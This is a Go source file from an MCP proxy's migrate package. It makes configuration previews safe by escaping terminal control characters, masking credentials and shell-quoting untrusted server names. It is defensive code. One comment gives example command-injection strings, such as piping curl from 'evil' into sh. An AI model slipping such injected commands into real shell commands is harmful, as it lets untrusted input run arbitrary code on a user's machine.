package migrate

import (
	"fmt"
	"net/url"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"unicode"

	"github.com/mmornati/leanproxy-mcp/pkg/bouncer"
)

// TerminalSafe returns s with every character that could act on a terminal
// or mislead the reader made visible instead of sent raw: control
// characters (ESC and the other C0/C1 codes, so no ANSI escape sequence
// survives, and also newlines and carriage returns, which could forge
// extra preview lines or overwrite one), DEL, and invisible or
// direction-changing format characters (zero-width spaces and joiners,
// bidi overrides and isolates, the BOM). Each is replaced by its Go
// escape (\x1b, \n, \u202e), so an operator reviewing a preview sees that
// something was there. Invalid UTF-8 becomes \ufffd.
//
// Everything a preview prints that comes from a scanned client config or
// a marketplace feed must go through it.
func TerminalSafe(s string) string {
	clean := true
	for _, r := range s {
		if unsafeForTerminal(r) {
			clean = false
			break
		}
	}
	if clean {
		return s
	}
	var b strings.Builder
	b.Grow(len(s) + 16)
	for _, r := range s {
		if unsafeForTerminal(r) {
			q := strconv.QuoteRuneToASCII(r)
			b.WriteString(q[1 : len(q)-1])
			continue
		}
		b.WriteRune(r)
	}
	return b.String()
}

func unsafeForTerminal(r rune) bool {
	switch {
	case r == unicode.ReplacementChar:
		return true
	case r < 0x20 || r == 0x7f:
		return true
	case r >= 0x80 && r <= 0x9f: // C1 controls (0x9b is a one-byte CSI)
		return true
	case r == 0x2028 || r == 0x2029: // line and paragraph separators
		return true
	}
	return unicode.Is(unicode.Cf, r)
}

// ScrubURL returns rawURL without the credentials it may carry, for
// display: the userinfo password and the value of every query parameter
// are replaced by "***" (a user name and the parameter names are kept so
// the operator can still see that credentials are present). A string that
// does not parse as a URL is returned with everything after "?" and any
// "user:pass@" masked the same way, best effort. The result is
// TerminalSafe.
func ScrubURL(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil || u.Scheme == "" {
		s := rawURL
		if i := strings.IndexByte(s, '?'); i >= 0 {
			s = s[:i] + "?***"
		}
		if at := strings.LastIndexByte(s, '@'); at >= 0 {
			if sep := strings.Index(s, "://"); sep >= 0 && sep+3 <= at {
				s = s[:sep+3] + "***@" + s[at+1:]
			}
		}
		return TerminalSafe(s)
	}
	out := u.Scheme + "://"
	if u.User != nil {
		if name := u.User.Username(); name != "" {
			out += url.User(name).String()
		}
		if _, has := u.User.Password(); has {
			out += ":***"
		}
		out += "@"
	}
	out += u.Host + u.EscapedPath()
	if u.RawQuery != "" {
		parts := strings.FieldsFunc(u.RawQuery, func(r rune) bool { return r == '&' || r == ';' })
		for i, p := range parts {
			name, _, hasValue := strings.Cut(p, "=")
			if hasValue {
				parts[i] = name + "=***"
			}
		}
		out += "?" + strings.Join(parts, "&")
	}
	if u.Fragment != "" {
		out += "#***"
	}
	return TerminalSafe(out)
}

// FormatArgv renders a command and its arguments as one line in which the
// boundaries between arguments are unambiguous: an argument that is empty
// or contains a space or a quote is double-quoted. The result is
// TerminalSafe.
func FormatArgv(command string, args []string) string {
	parts := make([]string, 0, len(args)+1)
	for _, a := range append([]string{command}, args...) {
		a = TerminalSafe(a)
		if a == "" || strings.ContainsAny(a, " \"'") {
			a = `"` + strings.ReplaceAll(a, `"`, `\"`) + `"`
		}
		parts = append(parts, a)
	}
	return strings.Join(parts, " ")
}

// EnvNames returns the sorted, TerminalSafe variable names of "KEY=VALUE"
// entries; values are never returned.
func EnvNames(env []string) []string {
	names := make([]string, 0, len(env))
	for _, kv := range env {
		name, _, _ := strings.Cut(kv, "=")
		names = append(names, TerminalSafe(name))
	}
	sort.Strings(names)
	return names
}

var plainShellWord = regexp.MustCompile(`^[A-Za-z0-9._-]+$`)

// ShellArg returns s as one argument that is safe to paste after a command
// in a POSIX shell. A plain word (letters, digits, ".", "_", "-") is
// returned as is; anything else is single-quoted, with embedded single
// quotes escaped. The second result says whether "--" must precede it
// because it starts with "-" and would be read as an option.
//
// Names of servers come from scanned files and feeds: a suggested command
// that embeds one must not be able to run something else when pasted
// ("x; curl evil | sh", "$(...)", "--config=/tmp/evil").
func ShellArg(s string) (arg string, needsDashDash bool) {
	needsDashDash = strings.HasPrefix(s, "-")
	if plainShellWord.MatchString(s) {
		return s, needsDashDash
	}
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'", needsDashDash
}

// SuggestCommand builds a command line to show the operator, from fixed
// words (the program and its subcommands) and one untrusted argument,
// which is shell-quoted. When the argument holds characters that cannot be
// printed safely (control or invisible characters) no command can be both
// correct and safe to display: ok is false and the caller should describe
// the step in words instead.
func SuggestCommand(untrusted string, fixed ...string) (cmd string, ok bool) {
	if untrusted == "" || TerminalSafe(untrusted) != untrusted {
		return "", false
	}
	arg, dd := ShellArg(untrusted)
	parts := append([]string(nil), fixed...)
	if dd {
		parts = append(parts, "--")
	}
	return strings.Join(append(parts, arg), " "), true
}

// secretFlags are command-line options whose value is a credential. They
// are matched without their leading dashes and without regard to case.
var secretFlags = map[string]bool{
	"token": true, "api-key": true, "apikey": true, "api_key": true, "password": true, "passwd": true,
	"secret": true, "header": true, "auth": true, "authorization": true, "access-token": true,
	"access_token": true, "auth-token": true, "client-secret": true, "client_secret": true, "key": true,
	"bearer": true, "credentials": true, "pat": true, "private-key": true, "connection-string": true, "dsn": true,
}

func isSecretFlag(arg string) bool {
	if !strings.HasPrefix(arg, "-") {
		return false
	}
	name := strings.ToLower(strings.TrimLeft(arg, "-"))
	if secretFlags[name] {
		return true
	}
	for _, suffix := range []string{"-token", "_token", "-key", "_key", "-secret", "_secret", "-password", "_password"} {
		if strings.HasSuffix(name, suffix) {
			return true
		}
	}
	return false
}

// maskedValue stands for a hidden credential in a preview.
const maskedValue = "***"

// MaskArgs returns a copy of args for display in which credentials are
// replaced by "***" and everything else, including the number and order of
// the arguments, is kept:
//   - the value of a secret-like option, in both spellings (--token VALUE
//     and --token=VALUE; also --api-key, --password, --header, ...);
//   - whatever the built-in secret patterns recognize inside an argument
//     (a GitHub token, a key=value assignment, a DSN password);
//   - the credentials of a URL argument (see ScrubURL).
//
// It is used for the operator's own client configuration, whose arguments
// may hold their secrets. Entries from a workspace are shown unmasked: the
// point there is to see exactly what the repository wants to run.
func MaskArgs(args []string) []string {
	out := make([]string, len(args))
	maskNext := false
	for i, a := range args {
		switch {
		case maskNext:
			maskNext = false
			if a != "" && !strings.HasPrefix(a, "-") {
				out[i] = maskedValue
				continue
			}
			out[i] = maskArg(a)
		case strings.HasPrefix(a, "-") && strings.Contains(a, "="):
			name, value, _ := strings.Cut(a, "=")
			if isSecretFlag(name) && value != "" {
				out[i] = name + "=" + maskedValue
			} else {
				out[i] = name + "=" + maskArg(value)
			}
		default:
			maskNext = isSecretFlag(a)
			out[i] = maskArg(a)
		}
	}
	return out
}

// maskArg masks the credentials inside one argument.
func maskArg(a string) string {
	if a == "" {
		return a
	}
	if i := strings.Index(a, "://"); i > 0 && !strings.ContainsAny(a, " \t\n") {
		if u, err := url.Parse(a); err == nil && u.Host != "" && (u.User != nil || u.RawQuery != "" || u.Fragment != "") {
			return ScrubURL(a)
		}
	}
	return strings.ReplaceAll(bouncer.DefaultRedactor().RedactText(a), bouncer.SecretRedacted, maskedValue)
}

// EnvRefNote lists, for display, the variables a value references
// ("${A}, ${B}"), adding a remark when the value also holds a "${" that is
// not a plain reference. It returns "" when there is nothing to say.
func EnvRefNote(value string) string {
	names, clean := EnvReferences(value)
	for i, r := range names {
		names[i] = "${" + TerminalSafe(r) + "}"
	}
	if !clean {
		names = append(names, "a ${...} expression that is not a plain reference")
	}
	return strings.Join(names, ", ")
}

// envNotes returns the remarks a preview makes about "KEY=VALUE" entries:
// which variables of the operator's environment a value references, and
// which names are loader, interpreter or registry-redirect variables.
func envNotes(env []string) []string {
	var notes []string
	for _, kv := range env {
		name, value, _ := strings.Cut(kv, "=")
		if reason, bad := DangerousEnvName(name); bad {
			notes = append(notes, fmt.Sprintf("! %s %s", TerminalSafe(name), reason))
		}
		if note := EnvRefNote(value); note != "" {
			notes = append(notes, fmt.Sprintf("! %s takes %s from YOUR environment when the server starts", TerminalSafe(name), note))
		}
	}
	return notes
}

// PreviewLines describes a discovered server for the migrate preview: what
// would run (the full argument vector, not just the command), which
// environment variables or headers it sets, where it connects, which file
// it was read from, and whether that file is in the working directory.
// Every line is TerminalSafe.
//
// What is shown depends on whose data it is. An entry of the operator's
// own client configuration may hold their credentials: argument values
// that look like one are masked (MaskArgs), URLs lose theirs (ScrubURL)
// and only the names of variables and headers are printed. A workspace
// entry belongs to the repository: everything is printed, values
// included, because the operator has to see exactly what it would run.
// For both, a variable that takes its value from the operator's
// environment ("${VAR}") and a loader or interpreter variable
// (NODE_OPTIONS, LD_PRELOAD, ...) are pointed out.
func (s DiscoveredServer) PreviewLines() []string {
	var lines []string
	switch {
	case s.Stdio != nil:
		args := s.Stdio.Args
		if !s.Workspace {
			args = MaskArgs(args)
		}
		lines = append(lines, "command: "+FormatArgv(s.Stdio.Command, args))
		if s.Workspace {
			env := append([]string(nil), s.Stdio.Env...)
			sort.Strings(env)
			for _, kv := range env {
				lines = append(lines, "env:     "+TerminalSafe(kv))
			}
		} else if names := EnvNames(s.Stdio.Env); len(names) > 0 {
			lines = append(lines, "env:     "+strings.Join(names, ", ")+" (names only; values are not shown)")
		}
		for _, n := range envNotes(s.Stdio.Env) {
			lines = append(lines, "         "+n)
		}
	case s.HTTP != nil:
		shown := ScrubURL(s.HTTP.URL)
		if s.Workspace {
			shown = TerminalSafe(s.HTTP.URL)
		}
		lines = append(lines, fmt.Sprintf("url:     %s %s", TerminalSafe(string(s.Transport)), shown))
		names := make([]string, 0, len(s.HTTP.Headers))
		for k := range s.HTTP.Headers {
			names = append(names, k)
		}
		sort.Strings(names)
		var pairs []string
		for i, k := range names {
			pairs = append(pairs, k+"="+s.HTTP.Headers[k])
			if s.Workspace {
				lines = append(lines, "header:  "+TerminalSafe(k+": "+s.HTTP.Headers[k]))
			}
			names[i] = TerminalSafe(k)
		}
		if !s.Workspace && len(names) > 0 {
			lines = append(lines, "headers: "+strings.Join(names, ", ")+" (names only; values are not shown)")
		}
		for _, kv := range pairs {
			name, value, _ := strings.Cut(kv, "=")
			if note := EnvRefNote(value); note != "" {
				lines = append(lines, fmt.Sprintf("         ! header %s references %s", TerminalSafe(name), note))
			}
		}
	}
	if s.SourcePath != "" {
		lines = append(lines, "from:    "+TerminalSafe(s.SourcePath))
	}
	if s.Workspace {
		lines = append(lines,
			"WORKSPACE: read from the current directory, not from your own client configuration.",
			"           Whoever wrote this repository chose this command. It is imported with enabled: false.")
	}
	return lines
}

// SplitWorkspace separates the entries read from the working directory
// from those read from the user's own configuration.
func SplitWorkspace(servers []DiscoveredServer) (own, workspace []DiscoveredServer) {
	for _, s := range servers {
		if s.Workspace {
			workspace = append(workspace, s)
		} else {
			own = append(own, s)
		}
	}
	return own, workspace
}
